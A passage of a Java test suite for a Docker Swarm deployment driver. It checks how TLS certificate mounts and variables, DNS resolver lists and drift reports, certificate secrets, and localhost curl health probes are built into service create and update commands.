            edge, "qits-edge-letsencrypt", List.of("qits-edge-letsencrypt|/work/.letsencrypt")));
  }

  @Test
  void anUpdateRemovesTheUndeclaredWholeVolume() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(
        "ContainerSpec.Mounts",
        result(0, "qits-edge-letsencrypt|/work/.letsencrypt\nqits-edge-letsencrypt|/run/qits/tls\n"));

    driver.apply(tlsWithCertificate("4a1f").withAccess(DIRECT));

    List<String> update = cli.matching("service update");
    assertEquals(
        List.of("/work/.letsencrypt", "/run/qits/tls"), after(update, "--mount-rm"), update.toString());
  }

  @Test
  void droppingTlsRemovesTheMountAndItsVariables() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, "qits-edge-letsencrypt|/run/qits/tls\n"));
    cli.script(
        "ContainerSpec.Env",
        result(
            0,
            "QITS_TLS_CERT_FILE=/run/qits/tls/current/lets-encrypt.crt\n"
                + "QITS_TLS_KEY_FILE=/run/qits/tls/current/lets-encrypt.key\n"));

    driver.apply(spec());

    List<String> update = cli.matching("service update");
    assertEquals(List.of("/run/qits/tls"), after(update, "--mount-rm"), update.toString());
    assertTrue(
        after(update, "--env-rm").containsAll(List.of("QITS_TLS_CERT_FILE", "QITS_TLS_KEY_FILE")),
        update.toString());
  }

  @Test
  void aServiceHandedACertificateKeepsItsVariables() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(
        "ContainerSpec.Env", result(0, "QITS_TLS_CERT_FILE=/run/secrets/qits-tls.crt\n"));

    driver.apply(tlsWithCertificate("4a1f").withAccess(DIRECT));

    List<String> update = cli.matching("service update");
    assertFalse(after(update, "--env-rm").contains("QITS_TLS_CERT_FILE"), update.toString());
  }

  @Test
  void aServiceWithNoCertificateLosesTheVariablesThatNamedTheOldMount() {
    // qits-3261: without a certificate (a cold boot), a pair left at /run/qits/tls would name files
    // the removed mount took with it.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, "qits-edge-letsencrypt|/run/qits/tls\n"));
    cli.script(
        "ContainerSpec.Env",
        result(
            0,
            "QITS_TLS_CERT_FILE=/run/qits/tls/current/lets-encrypt.crt\n"
                + "QITS_TLS_KEY_FILE=/run/qits/tls/current/lets-encrypt.key\n"));

    driver.apply(spec().withAccess(DIRECT));

    List<String> update = cli.matching("service update");
    assertEquals(List.of("/run/qits/tls"), after(update, "--mount-rm"), update.toString());
    assertTrue(
        after(update, "--env-rm").containsAll(List.of("QITS_TLS_CERT_FILE", "QITS_TLS_KEY_FILE")),
        update.toString());
  }

  /** qits-public's own spelling: the certificate volume under `volumes:`, no `tls:` key. */
  private static final DeploymentDriver.VolumeMount DECLARED_CERTIFICATE =
      new DeploymentDriver.VolumeMount("qits-edge-letsencrypt", "/run/qits/tls", true, true);

  @Test
  void anUpdateKeepsACertificateMountTheVolumesDeclare() {
    // 2026-12-07: every update of qits-public rolled back. It declares the volume itself and has no
    // `tls:` key, and the delta took the live mount for the deployer's own and removed it, so the
    // new task had no certificate and never got ready.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, "qits-edge-letsencrypt|/run/qits/tls\n"));

    driver.apply(spec(List.of(DECLARED_CERTIFICATE)));

    assertTrue(cli.matching("service rm").isEmpty(), "a rolling update, never a recreate");
    List<String> update = cli.matching("service update");
    assertFalse(update.isEmpty(), "updated");
    assertFalse(update.contains("--mount-rm"), update.toString());
    assertFalse(update.contains("--mount-add"), update.toString());
  }

  @Test
  void tlsWildcardBesideTheSameDeclaredVolumeAddsNoSecondMount() {
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec = spec(List.of(DECLARED_CERTIFICATE)).withAccess(DIRECT);

    List<String> created = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(
        1,
        created.stream().filter(token -> token.contains("target=/run/qits/tls")).count(),
        "one mount at the target, or docker refuses the create: " + created);

    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, "qits-edge-letsencrypt|/run/qits/tls\n"));
    driver.apply(spec);
    List<String> update = cli.matching("service update");
    assertFalse(update.contains("--mount-rm"), update.toString());
    assertFalse(update.contains("--mount-add"), update.toString());
  }

  @Test
  void theCertificateDeltaRemovesOnlyTheOldDeployerMount() {
    String volume = SwarmDeploymentDriver.LEGACY_TLS_VOLUME;
    List<String> held = List.of(volume + "|/run/qits/tls");
    List<String> other = List.of("someone-elses-volume|/run/qits/tls");
    SwarmDeploymentDriver.TlsDelta none = new SwarmDeploymentDriver.TlsDelta(List.of());
    // Declared under volumes: never touched.
    assertEquals(none, SwarmDeploymentDriver.tlsDelta(true, () -> false, volume, held));
    // A bind or a config mount at the target: the create path's own, it stays.
    assertEquals(none, SwarmDeploymentDriver.tlsDelta(false, () -> true, volume, held));
    // Another source at the target was never the deployer's.
    assertEquals(none, SwarmDeploymentDriver.tlsDelta(false, () -> false, volume, other));
    assertEquals(none, SwarmDeploymentDriver.tlsDelta(false, () -> false, volume, List.of()));
    // The deployer's own old mount: removed.
    assertEquals(
        new SwarmDeploymentDriver.TlsDelta(List.of("/run/qits/tls")),
        SwarmDeploymentDriver.tlsDelta(false, () -> false, volume, held));
  }

  @Test
  void theLiveAccessLabelsReadBack() {
    assertEquals(
        java.util.Optional.of(DIRECT),
        SwarmDeploymentDriver.accessOf("direct\nwildcard\ntrue\n"));
    assertEquals(
        java.util.Optional.of(AccessShape.NONE),
        SwarmDeploymentDriver.accessOf("<no value>\n<no value>\n<no value>\n"));
    assertEquals(
        java.util.Optional.empty(),
        SwarmDeploymentDriver.accessOf("sideways\n<no value>\n<no value>\n"),
        "a word this build does not know is not a guess");
  }

  // --- dns_resolver (qits-3256 B1) ----------------------------------------------------------------

  @Test
  void aDeclaredResolverIsNeverHandedResolvers() {
    SwarmDeploymentDriver driver = driverWithUpstreams();
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec spec =
        exposed(DeploymentDriver.Exposure.PRIVATE).withAccess(AccessShape.NONE.withDnsResolver(true));

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertEquals(List.of(), dnsArguments(argv, "--dns"), argv.toString());
    assertFalse(driver.wantsPrivateEdgeResolvers(spec));
    assertTrue(
        driver.wantsPrivateEdgeResolvers(exposed(DeploymentDriver.Exposure.PRIVATE)),
        "the same service without the key resolves through the edge");
  }

  // --- resolver drift by rolling update (qits-3256 B2) --------------------------------------------

  @Test
  void aResolverMoveTheSortKeepsInOrderIsARollingDelta() {
    SwarmDeploymentDriver.ResolverMove move =
        SwarmDeploymentDriver.resolverMove(
            List.of("10.231.0.5", "185.12.64.1"), List.of("10.231.0.9", "185.12.64.1"));
    assertTrue(move.rolling(), move.toString());
    assertNull(move.recreate());
    assertEquals(List.of("10.231.0.5"), move.removals(), "the shared upstream is never removed");
    assertEquals(List.of("10.231.0.9"), move.additions());
  }

  @Test
  void aResolverMoveTheSortWouldReorderStillRecreates() {
    // "1.1.1.1" sorts before "10.231.0.9": the CLI would ask the upstream first.
    SwarmDeploymentDriver.ResolverMove move =
        SwarmDeploymentDriver.resolverMove(
            List.of("10.231.0.5", "1.1.1.1"), List.of("10.231.0.9", "1.1.1.1"));
    assertFalse(move.rolling());
    assertEquals("[10.231.0.5, 1.1.1.1]", move.recreate());
  }

  @Test
  void theSameServersWithTheVipFirstAreNoDrift() {
    // What a rolling update leaves: the CLI's sort, the VIP still first.
    assertEquals(
        SwarmDeploymentDriver.ResolverMove.NONE,
        SwarmDeploymentDriver.resolverMove(
            List.of("10.231.0.9", "185.12.64.1", "8.8.8.8"),
            List.of("10.231.0.9", "8.8.8.8", "185.12.64.1")));
    // The same servers with an upstream first cannot be fixed by a delta: recreate.
    assertNotNull(
        SwarmDeploymentDriver.resolverMove(
                List.of("185.12.64.1", "10.231.0.9"), List.of("10.231.0.9", "185.12.64.1"))
            .recreate());
  }

  @Test
  void aPrivateServiceWhoseResolverVipMovedIsUpdatedNotRecreated() {
    SwarmDeploymentDriver driver = driver();
    driver.resolvConf =
        resolvConf("nameserver 127.0.0.11\n# ExtServers: [185.12.64.1]\n").toString();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    scriptLiveNetworks(PRIVATE_NET_ID + "\n");
    scriptPrivateEdge("10.231.0.9");
    cli.script(
        SwarmDeploymentDriver.SPEC_DNS_FORMAT,
        result(0, "{\"Nameservers\":[\"10.231.0.5\",\"185.12.64.1\"]}\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertTrue(cli.matching("service rm").isEmpty(), "the VIP of the service stays: no recreate");
    List<String> update = cli.matching("service update");
    assertEquals(List.of("10.231.0.5"), after(update, "--dns-rm"), update.toString());
    assertEquals(List.of("10.231.0.9"), after(update, "--dns-add"), update.toString());
  }

  // --- the resolver drift report (qits-3256) -----------------------------------------------------

  @Test
  void theResolverDriftReportSaysWhatEachPrivateServicesNextDeploymentDoes() {
    SwarmDeploymentDriver driver = driver();
    driver.resolvConf =
        resolvConf("nameserver 127.0.0.11\n# ExtServers: [185.12.64.1]\n").toString();
    // The edge first: the list query below would match its lookup too.
    scriptPrivateEdge("10.231.0.9");
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name=qits-edge-overlay",
        result(0, ""));
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name",
        result(0, "id1\nid2\nid3\nid4\nid5\n"));
    cli.script(
        "service inspect --format " + SwarmDeploymentDriver.SERVICE_ALL_LABELS_FORMAT,
        result(
            0,
            "dev-a\t{\"qits.platform.deployments.app-name\":\"a\","
                + "\"qits.platform.deployments.exposure\":\"private\"}\n"
                + "dev-b\t{\"qits.platform.deployments.app-name\":\"b\","
                + "\"qits.platform.deployments.exposure\":\"private\"}\n"
                + "dev-c\t{\"qits.platform.deployments.app-name\":\"c\","
                + "\"qits.platform.deployments.exposure\":\"private\"}\n"
                + "dev-qits-edge-private\t{\"qits.platform.deployments.app-name\":"
                + "\"qits-edge-private\",\"qits.platform.deployments.exposure\":\"private\"}\n"
                + "dev-pub\t{\"qits.platform.deployments.app-name\":\"pub\","
                + "\"qits.platform.deployments.exposure\":\"public\"}\n"));
    cli.script(
        SwarmDeploymentDriver.SPEC_DNS_FORMAT,
        result(0, "{\"Nameservers\":[\"10.231.0.9\",\"185.12.64.1\"]}\n"),
        result(0, "{\"Nameservers\":[\"10.231.0.5\",\"185.12.64.1\"]}\n"),
        result(0, "{\"Nameservers\":[]}\n"));

    var report = driver.resolverDrift().orElseThrow();

    assertEquals(List.of("10.231.0.9", "185.12.64.1"), report.wanted());
    assertNull(report.why());
    assertEquals(
        List.of("dev-a", "dev-b", "dev-c"),
        report.services().stream().map(service -> service.service()).toList(),
        "neither an edge nor a public service is listed");
    assertEquals(
        List.of("match", "rolling", "none"),
        report.services().stream().map(service -> service.verdict()).toList());
    assertTrue(cli.matching("service update").isEmpty(), "read-only");
  }

  // --- qits-dns is the resolver (qits-3270) --------------------------------------------------------

  private static final String DNS_LS =
      "service ls -q --filter label=qits.platform.deployments.app-name=qits-dns";

  /** The shipped preference since qits-3270: qits-dns first, the edges as fallback. */
  private SwarmDeploymentDriver dnsFirstDriver() {
    SwarmDeploymentDriver driver = driver();
    driver.resolverApplications =
        Optional.of(List.of("qits-dns", "qits-edge-overlay", "qits-edge-private"));
    driver.resolvConf =
        resolvConf("nameserver 127.0.0.11\n# ExtServers: [185.12.64.1]\n").toString();
    return driver;
  }

  /** Exactly one qits-dns service and its VIP. Call it BEFORE the edges' scripts. */
  private void scriptQitsDns(String vip) {
    cli.script(DNS_LS, result(0, "dnssvc0000001\n"));
    cli.script(" dnssvc0000001", result(0, PRIVATE_NET_ID + " " + vip + "/20\n"));
  }

  @Test
  void theShippedPreferenceAsksQitsDnsFirst() throws Exception {
    String key = "qits.deployments.swarm.private-edge.resolver-applications";
    List<String> found = new ArrayList<>();
    var files = getClass().getClassLoader().getResources("META-INF/microprofile-config.properties");
    while (files.hasMoreElements()) {
      java.util.Properties shipped = new java.util.Properties();
      try (var in = files.nextElement().openStream()) {
        shipped.load(in);
      }
      if (shipped.getProperty(key) != null) {
        found.add(shipped.getProperty(key));
      }
    }
    // qits-3261: the edge variants are no fallback any more.
    assertEquals(List.of("qits-dns"), found);
  }

  @Test
  void aPrivateServiceResolvesAtTheQitsDnsVip() {
    SwarmDeploymentDriver driver = dnsFirstDriver();
    scriptQitsDns("10.231.0.12");
    scriptOverlayEdge("10.231.0.8");
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PRIVATE);

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertEquals(List.of("10.231.0.12", "185.12.64.1"), dnsArguments(argv, "--dns"), argv.toString());
    assertEquals(0, cli.count(OVERLAY_LS), "the overlay edge is not on the path once qits-dns runs");
  }

  @Test
  void qitsDnsItselfGetsNoResolver() {
    SwarmDeploymentDriver driver = dnsFirstDriver();
    scriptQitsDns("10.231.0.12");
    scriptOverlayEdge("10.231.0.8");
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec dns =
        shaped("qits-dns", "dev-qits-dns", DeploymentDriver.Exposure.PRIVATE)
            .withAccess(AccessShape.NONE.withDnsResolver(true));

    List<String> argv = driver.buildCreateArgv(dns, "dev-qits-dns", driver.collapse(dns));

    assertEquals(List.of(), dnsArguments(argv, "--dns"), argv.toString());
    assertFalse(driver.wantsPrivateEdgeResolvers(dns));
  }

  @Test
  void aColdBootBeforeQitsDnsResolvesThroughTheOverlayEdge() {
    SwarmDeploymentDriver driver = dnsFirstDriver();
    cli.script(DNS_LS, result(0, ""));
    scriptOverlayEdge("10.231.0.8");
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec spec = exposed(DeploymentDriver.Exposure.PRIVATE);

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertEquals(List.of("10.231.0.8", "185.12.64.1"), dnsArguments(argv, "--dns"));
    assertEquals(1, cli.count(DNS_LS), "qits-dns was asked first and is skipped while absent");
  }

  /** Four private services and qits-dns, labelled; their live lists in this order. */
  private void scriptPrivateServices(String... dnsAnswers) {
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name",
        result(0, "id1\nid2\nid3\nid4\nid5\n"));
    cli.script(
        "service inspect --format " + SwarmDeploymentDriver.SERVICE_ALL_LABELS_FORMAT,
        result(
            0,
            "dev-a\t{\"qits.platform.deployments.app-name\":\"a\","
                + "\"qits.platform.deployments.exposure\":\"private\"}\n"
                + "dev-b\t{\"qits.platform.deployments.app-name\":\"b\","
                + "\"qits.platform.deployments.exposure\":\"private\"}\n"
                + "dev-c\t{\"qits.platform.deployments.app-name\":\"c\","
                + "\"qits.platform.deployments.exposure\":\"private\"}\n"
                + "dev-own\t{\"qits.platform.deployments.app-name\":\"own\","
                + "\"qits.platform.deployments.exposure\":\"private\"}\n"
                + "dev-qits-dns\t{\"qits.platform.deployments.app-name\":\"qits-dns\","
                + "\"qits.platform.deployments.exposure\":\"private\"}\n"));
    List<ContainerProcess.Result> answers = new ArrayList<>();
    for (String answer : dnsAnswers) {
      answers.add(result(0, "{\"Nameservers\":" + answer + "}\n"));
    }
    cli.script(SwarmDeploymentDriver.SPEC_DNS_FORMAT, answers.toArray(ContainerProcess.Result[]::new));
  }

  @Test
  void aServiceCreatedBeforeTheChangeKeepsItsListAndTheReportSaysSo() {
    SwarmDeploymentDriver driver = dnsFirstDriver();
    scriptQitsDns("10.231.0.12");
    scriptOverlayEdge("10.231.0.8");
    scriptPrivateEdge("10.231.0.5");
    scriptPrivateServices(
        "[\"10.231.0.12\",\"185.12.64.1\"]",
        "[\"10.231.0.8\",\"185.12.64.1\"]",
        "[]",
        "[\"10.231.0.8\",\"185.12.64.1\"]");

    var report = driver.resolverDrift().orElseThrow();

    assertEquals(List.of("10.231.0.12", "185.12.64.1"), report.wanted());
    assertEquals(
        List.of("dev-a:match", "dev-b:rolling", "dev-c:none", "dev-own:rolling"),
        report.services().stream().map(row -> row.service() + ":" + row.verdict()).toList(),
        "qits-dns is a resolver application, so it is not listed");
    assertTrue(cli.matching("service update").isEmpty(), "the report changes nothing");
  }

  @Test
  void alignMovesOnlyTheRollingServicesAndNeverThisDeployer() {
    SwarmDeploymentDriver driver = dnsFirstDriver();
    driver.hostnameFile = hostnameFile("this-task-container");
    cli.script("Config.Labels", result(0, "dev-own"));
    scriptQitsDns("10.231.0.12");
    scriptOverlayEdge("10.231.0.8");
    scriptPrivateEdge("10.231.0.5");
    scriptPrivateServices(
        "[\"10.231.0.12\",\"185.12.64.1\"]",
        "[\"10.231.0.8\",\"185.12.64.1\"]",
        "[]",
        "[\"10.231.0.8\",\"185.12.64.1\"]");

    List<String> sentences = driver.alignResolvers().orElseThrow();

    List<List<String>> updates =
        cli.calls.stream().filter(argv -> argv.contains("update")).toList();
    assertEquals(
        List.of(
            List.of(
                "docker", "service", "update", "--detach",
                "--dns-rm", "10.231.0.8", "--dns-add", "10.231.0.12", "dev-b")),
        updates,
        "a rolling --dns update of dev-b alone: nothing else in its spec, its VIP stays");
    assertTrue(sentences.stream().anyMatch(line -> line.startsWith("dev-b moved")), sentences.toString());
    assertTrue(sentences.stream().anyMatch(line -> line.startsWith("dev-c left")), sentences.toString());
    assertTrue(sentences.stream().anyMatch(line -> line.startsWith("dev-own left")), sentences.toString());
  }

  @Test
  void alignWithNoResolverMovesNothing() {
    SwarmDeploymentDriver driver = dnsFirstDriver();
    cli.script(DNS_LS, result(1, "Cannot connect to the Docker daemon"));
    scriptPrivateEdge("10.231.0.5");

    List<String> sentences = driver.alignResolvers().orElseThrow();

    assertTrue(sentences.get(0).startsWith("nothing moved"), sentences.toString());
    assertTrue(cli.matching("service update").isEmpty());
  }

  @Test
  void qitsDnsMovingItsVipAlignsServicesThisProcessNeverDeployed() {
    // A deployer that restarted keeps no specs; the qits-dns recreate must still reach them.
    SwarmDeploymentDriver driver = dnsFirstDriver();
    cli.script(DNS_LS, result(0, ""));
    cli.script(" dnssvc0000001", result(0, PRIVATE_NET_ID + " 10.231.0.12/20\n"));
    scriptOverlayEdge("10.231.0.8");
    scriptPrivateEdge("10.231.0.5");
    DeploymentDriver.ServiceSpec dns =
        shaped("qits-dns", "dev-qits-dns", DeploymentDriver.Exposure.PRIVATE)
            .withAccess(AccessShape.NONE.withDnsResolver(true));
    cli.script("--format {{.ID}} dev-qits-dns", result(1, "no such service"));
    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, driver.apply(dns).outcome());

    cli.script(DNS_LS, result(0, "dnssvc0000001\n"));
    scriptPrivateServices(
        "[\"10.231.0.8\",\"185.12.64.1\"]",
        "[\"10.231.0.8\",\"185.12.64.1\"]",
        "[]",
        "[\"10.231.0.12\",\"185.12.64.1\"]");
    cli.script(
        SwarmDeploymentDriver.UPDATE_STATUS_FORMAT + " dev-qits-dns", result(0, "completed||"));
    cli.calls.clear();

    driver.awaitConverged("dev-qits-dns", Duration.ofSeconds(5));

    List<List<String>> updates =
        cli.calls.stream().filter(argv -> argv.contains("update")).toList();
    assertEquals(2, updates.size(), updates.toString());
    for (List<String> update : updates) {
      assertEquals(List.of("10.231.0.12"), after(update, "--dns-add"), update.toString());
      assertEquals(List.of("10.231.0.8"), after(update, "--dns-rm"), update.toString());
    }
    assertEquals(0, cli.count("service rm"), "nothing is recreated");
  }

  @Test
  void aRuntimeThatCannotListServicesStillAnswersAReport() {
    SwarmDeploymentDriver driver = driver();
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name", result(1, "daemon down"));
    var report = driver.resolverDrift().orElseThrow();
    assertEquals(List.of(), report.services());
    assertTrue(report.why().contains("could not list"), report.why());
  }

  // --- the public certificate (qits-3258) --------------------------------------------------------

  private static final DeploymentDriver.ResourceBinding CERTIFICATE =
      DeploymentDriver.ResourceBinding.certificate("CHAIN", "KEY", "4a1f");

  @Test
  void aCertificateIsHandedAsAResourceWithItsLabelsAndServedNames() {
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec =
        spec(DeploymentDriver.UpdateOrder.START_FIRST, List.of(CERTIFICATE))
            .withAccess(
                new AccessShape(AccessShape.Ingress.UNSET, true, false, false, null)
                    .withCertificateReload(AccessShape.CertificateReload.RESTART)
                    .withServedHosts(List.of("gateway.qits.wohlben.eu")));

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertTrue(
        after(argv, "--env")
            .containsAll(
                List.of(
                    "QITS_RESOURCE_CERTIFICATE_SERIAL=4a1f",
                    "QITS_TLS_CERT_FILE=/run/secrets/qits-tls.crt",
                    "QITS_TLS_KEY_FILE=/run/secrets/qits-tls.key",
                    "QITS_SERVED_HOSTS=gateway.qits.wohlben.eu")),
        argv.toString());
    assertNoKeyMaterialInTheEnv(argv);
    assertEquals(
        List.of(
            "source=qits-tls-4a1f-crt,target=qits-tls.crt,uid=0,gid=0,mode=0440",
            "source=qits-tls-4a1f-key,target=qits-tls.key,uid=0,gid=0,mode=0440"),
        afterEach(argv, "--secret"),
        argv.toString());
    assertTrue(
        after(argv, "--label")
            .containsAll(
                List.of(
                    "qits.platform.deployments.certificate-reload=restart",
                    "qits.platform.deployments.certificate-serial=4a1f",
                    "qits.platform.deployments.served-hosts=gateway.qits.wohlben.eu")),
        argv.toString());
  }

  // --- the TLS health probe (qits-3603) ----------------------------------------------------------

  private static final String TWO_CURLS =
      "curl -fsS http://localhost:8080/q/health/ready"
          + " && curl -fsSk --max-time 5 --resolve gateway.qits.wohlben.eu:443:127.0.0.1"
          + " https://gateway.qits.wohlben.eu/q/health/ready || exit 1";

  private static final String PLAIN_CURL = "curl -fsS http://localhost:8080/q/health/ready || exit 1";

  /** A `tls: wildcard` gateway serving {@code hosts}, with or without its certificate. */
  private DeploymentDriver.ServiceSpec tlsGateway(
      List<DeploymentDriver.ResourceBinding> resources, List<String> hosts) {
    return spec(DeploymentDriver.UpdateOrder.START_FIRST, resources)
        .withAccess(
            new AccessShape(AccessShape.Ingress.UNSET, true, false, false, null)
                .withCertificateReload(AccessShape.CertificateReload.RESTART)
                .withServedHosts(hosts));
  }

  @Test
  void aServiceThatTerminatesTlsIsProbedOnItsOwn443ForTheFirstServedName() {
    // qits-3558: an OOM inside Netty's TLS engine left every TLS response `bad record MAC` while
    // 8080 answered, so the gate stayed green. The plain probe stays; the 443 one is ANDed on.
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec =
        tlsGateway(List.of(CERTIFICATE), List.of("gateway.qits.wohlben.eu", "other.qits.wohlben.eu"));

    List<String> create = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(List.of(TWO_CURLS), after(create, "--health-cmd"), create.toString());

    // The update restates the gate, so a live service gains the probe on its next deployment.
    List<String> update = driver.buildUpdateArgv(spec, "dev-qits-gateway");
    assertEquals(List.of(TWO_CURLS), after(update, "--health-cmd"), update.toString());
  }

  /** {@code spec} with the repository's own {@code publishes:} (and nothing else) declared. */
  private static DeploymentDriver.ServiceSpec publishing(
      DeploymentDriver.ServiceSpec spec, String... publishes) {
    return spec.withShape(
        new DeclaredShape(List.of(), List.of(publishes), List.of(), spec.shape().capAdd()));
  }

  @Test
  void thePublicHostIsProbedForAHandshakeOnTheContainerPortItsTlsListensOn() {
    // qits-3523: qits-public publishes 443:8443 in host mode, so TLS listens on 8443 inside the
    // container; and its public port never serves health (`/q` is reserved there, every unclaimed
    // path is 404, another port in Host is 421). So: any HTTP status, no -f; a failed handshake
    // still fails the check. The plain probe is unchanged.
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec = publishing(isolatedPublicHost(), "443:8443");
    String expected =
        "curl -fsS http://localhost:8080/q/health/ready"
            + " && curl -sSk -o /dev/null --max-time 5 --resolve public.qits.wohlben.eu:8443:127.0.0.1"
            + " https://public.qits.wohlben.eu:8443/ || exit 1";

    List<String> create = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(List.of(expected), after(create, "--health-cmd"), create.toString());
    List<String> update = driver.buildUpdateArgv(spec, "dev-qits-gateway");
    assertEquals(List.of(expected), after(update, "--health-cmd"), update.toString());
  }

  @Test
  void aPublicHostWithoutAMappingIsProbedForAHandshakeOn443() {
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec = isolatedPublicHost();
    List<String> create = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(
        List.of(
            "curl -fsS http://localhost:8080/q/health/ready"
                + " && curl -sSk -o /dev/null --max-time 5 --resolve public.qits.wohlben.eu:443:127.0.0.1"
                + " https://public.qits.wohlben.eu/ || exit 1"),
        after(create, "--health-cmd"),
        create.toString());
  }

  @Test
  void anOrdinaryTlsServiceThatMaps443IsProbedForHealthOnItsTargetPort() {
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec =
        publishing(tlsGateway(List.of(CERTIFICATE), List.of("gateway.qits.wohlben.eu")), "443:8443");
    List<String> create = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(
        List.of(
            "curl -fsS http://localhost:8080/q/health/ready"
                + " && curl -fsSk --max-time 5 --resolve gateway.qits.wohlben.eu:8443:127.0.0.1"
                + " https://gateway.qits.wohlben.eu:8443/q/health/ready || exit 1"),
        after(create, "--health-cmd"),
        create.toString());
  }

  @Test
  void anOrdinaryTlsServiceKeepsItsProbeByteForByteWhatever443DoesNotMap() {
    // Every other tls: wildcard service: the probe qits-3603 shipped, unchanged — also with ports
    // published that are not 443, and with 443 published straight through or over udp.
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec base =
        tlsGateway(List.of(CERTIFICATE), List.of("gateway.qits.wohlben.eu"));
    for (DeploymentDriver.ServiceSpec spec :
        List.of(
            base,
            publishing(base, "8443:8443"),
            publishing(base, "443:443"),
            publishing(base, "443:8443/udp"))) {
      List<String> create = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
      assertEquals(List.of(TWO_CURLS), after(create, "--health-cmd"), create.toString());
    }
  }

  @Test
  void aTlsWildcardServiceWithoutACertificateIsProbedOnThePlainPortAlone() {
    // qits-3261: without a certificate the service starts without TLS, so there is no 443.
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec = tlsGateway(List.of(), List.of("gateway.qits.wohlben.eu"));

    List<String> create = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(List.of(PLAIN_CURL), after(create, "--health-cmd"), create.toString());
  }

  @Test
  void aTlsWildcardServiceThatServesNoNameIsProbedOnThePlainPortAlone() {
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec = tlsGateway(List.of(CERTIFICATE), List.of());

    List<String> create = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(List.of(PLAIN_CURL), after(create, "--health-cmd"), create.toString());
  }

  @Test
  void aHealthCmdStillReplacesTheProbeOfATlsService() {
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec base = spec();
    DeploymentDriver.ServiceSpec spec =
        new DeploymentDriver.ServiceSpec(
                base.environmentId(),
                base.environmentName(),
                base.applicationId(),
                base.applicationName(),
                base.deploymentId(),
                base.commitSha(),
                base.version(),
                base.deploymentName(),
                base.wireAlias(),
                base.networks(),
                base.imageRef(),
                null,
                "pg_isready -U postgres || exit 1",
                base.availableOnEnv(),
                base.updateOrder(),
                base.publishMode(),
                List.of(CERTIFICATE),
                base.volumes())
            .withAccess(
                new AccessShape(AccessShape.Ingress.UNSET, true, false, false, null)
                    .withCertificateReload(AccessShape.CertificateReload.RESTART)
                    .withServedHosts(List.of("gateway.qits.wohlben.eu")));

    List<String> create = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
    assertEquals(
        List.of("pg_isready -U postgres || exit 1"), after(create, "--health-cmd"), create.toString());
  }

  @Test
  void aServiceWhoseSettingsSwitchTlsOffIsProbedOnThePlainPortAlone() {
    // qits-ingress-core's DirectIngress.active: off when the value, stripped and lower-cased, is
    // `false`. The settings store is the deployment config the driver already reads per argv.
    for (String off : List.of("false", " FALSE ", "False")) {
      SwarmDeploymentDriver driver =
          driver(
              Map.of(
                  DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.env.QITS_INGRESS_TLS_ENABLED", off));
      DeploymentDriver.ServiceSpec spec =
